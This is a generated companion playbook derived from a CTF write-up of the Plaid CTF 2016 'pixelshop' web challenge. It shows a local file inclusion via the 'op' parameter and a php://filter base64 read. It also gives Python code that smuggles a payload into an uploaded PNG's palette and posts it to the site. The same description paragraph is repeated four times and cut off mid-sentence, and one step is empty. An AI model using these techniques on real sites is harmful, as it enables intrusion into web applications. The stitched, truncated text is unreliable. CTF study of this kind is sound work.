# web pixelshop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3FDBDB6193D27463`
> Repository: p4-team/ctf
> Original path: 2016-04-15-plaid-ctf/web_pixelshop/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-04-15-plaid-ctf/web_pixelshop/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** 2016 04 15 Plaid CTF
**Difficulty:** 

## Description

Everyone loves pixel art, and thanks to PixelShop you can now create pixel art from your browser! Exciting! ENG PL We get access to a webpage where we can upload icons (max 32x32) or even draw an icon with built-in editor. Those icons are then placed in /uploads directory with random name as png files. First thing we notice is the navigation on the page handled by a GET parameter op, eg http://pixelshop.pwning.xxx/?op=upload We try to put some other values there and we determine that it's a file inclusion for .php files. We use php filter-wrapper php://filter/read=convert.base64-encode/resource= to force base64 encoding of the included pages eg: http://pixelshop.pwning.xxx/?op=php://filter/r

## Concept

Everyone loves pixel art, and thanks to PixelShop you can now create pixel art from your browser! Exciting! ENG PL We get access to a webpage where we can upload icons (max 32x32) or even draw an icon with built-in editor. Those icons are then placed in /uploads directory with random name as png files. First thing we notice is the navigation on the page handled by a GET parameter op, eg http://pixelshop.pwning.xxx/?op=upload We try to put some other values there and we determine that it's a file inclusion for .php files. We use php filter-wrapper php://filter/read=convert.base64-encode/resource= to force base64 encoding of the included pages eg: http://pixelshop.pwning.xxx/?op=php://filter/r

## Objective

Reproduce the documented solution for web pixelshop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Pixelshop (Web, 300 points, 15 solves)
- Pixelshop (Web, 300 points, 15 solves) (command 2)
- Pixelshop (Web, 300 points, 15 solves) (command 3)

## Tools

python, file

## Phases

### exploitation: Pixelshop (Web, 300 points, 15 solves)

Everyone loves pixel art, and thanks to PixelShop you can now create pixel art from your browser! Exciting! ENG PL We get access to a webpage where we can upload icons (max 32x32) or even draw an icon with built-in editor. Those icons are then placed in /uploads directory with random name as png files. First thing we notice is the navigation on the page handled by a GET parameter op, eg http://pixelshop.pwning.xxx/?op=upload We try to put some other values there and we determine that it's a file

```python
def form_payload(payload):
    b = ["{:02x}".format(ord(c)) for c in binascii.unhexlify(payload)]
    for i in range(3-(len(b) % 3)): # padding
        b.append("00")
    data = []
    for i in range(0, len(b), 3):
        data.append('"#%s%s%s"' % (b[i], b[i + 1], b[i + 2]))
    return ",".join(data)
```

### exploitation: Pixelshop (Web, 300 points, 15 solves) (command 2)

Everyone loves pixel art, and thanks to PixelShop you can now create pixel art from your browser! Exciting! ENG PL We get access to a webpage where we can upload icons (max 32x32) or even draw an icon with built-in editor. Those icons are then placed in /uploads directory with random name as png files. First thing we notice is the navigation on the page handled by a GET parameter op, eg http://pixelshop.pwning.xxx/?op=upload We try to put some other values there and we determine that it's a file

```python
def edit_file(imagekey, palette_payload):
    base_url = "http://pixelshop.pwning.xxx/"
    url = base_url + "?op=save"
    img = ",".join(['0' for i in range(32 * 32)])
    payload = form_payload(palette_payload)
    jsonData = """
     {
       "pal": [%s],
       "im":[%s]
     }
    """ % (payload, img)
    data = {"imagekey": imagekey, "savedata": jsonData}
    result = requests.post(url, data=data)
    print(result.content)
    image_url = base_url + "uploads/" + imagekey + ".png"
    png = requests.get(image_url)
    print(" ".join("{:02x}".format(ord(c)) for c in png.content))
```

### exploitation: Pixelshop (Web, 300 points, 15 solves) (command 3)

Everyone loves pixel art, and thanks to PixelShop you can now create pixel art from your browser! Exciting! ENG PL We get access to a webpage where we can upload icons (max 32x32) or even draw an icon with built-in editor. Those icons are then placed in /uploads directory with random name as png files. First thing we notice is the navigation on the page handled by a GET parameter op, eg http://pixelshop.pwning.xxx/?op=upload We try to put some other values there and we determine that it's a file

## Source

- Repository: `p4-team/ctf`
- Path: `2016-04-15-plaid-ctf/web_pixelshop/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-04-15-plaid-ctf/web_pixelshop/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
